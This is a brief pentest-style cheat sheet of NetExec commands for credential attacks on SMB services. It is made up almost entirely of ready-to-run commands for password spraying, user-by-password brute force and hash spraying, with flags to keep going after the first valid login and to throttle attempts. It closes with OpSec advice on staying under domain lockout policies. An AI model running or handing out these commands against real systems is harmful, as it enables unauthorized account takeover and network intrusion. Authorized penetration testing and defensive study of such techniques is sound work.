# Password Spraying & Brute Force

```bash
# Spray one password across many users
nxc smb <target> -u ~/users.txt -p 'Summer2024!' --no-bruteforce --continue-on-success

# Brute force (user × pass combinations)
nxc smb <target> -u ~/users.txt -p ~/passwords.txt

# Hash spraying
nxc smb <target> -u ~/users.txt -H ~/hashes.txt --no-bruteforce

# Throttle to avoid lockouts
nxc smb <target> -u ~/users.txt -p 'Pass123' --jitter 3
nxc smb <target> -u ~/users.txt -p 'Pass123' --jitter 2-5

# IMPORTANT: --no-bruteforce pairs user[0]:pass[0], user[1]:pass[1], etc.
# Without it: every user × every password (full bruteforce)

# Keep going after first valid credential found
nxc smb <target> -u ~/users.txt -p 'Password' --continue-on-success
```

> ⚠️ **OpSec**: Jitter works per-host. Spraying against multiple hosts
> multiplies authentication attempts. Monitor domain lockout policy before
> spraying (use `--pass-pol` first).

---
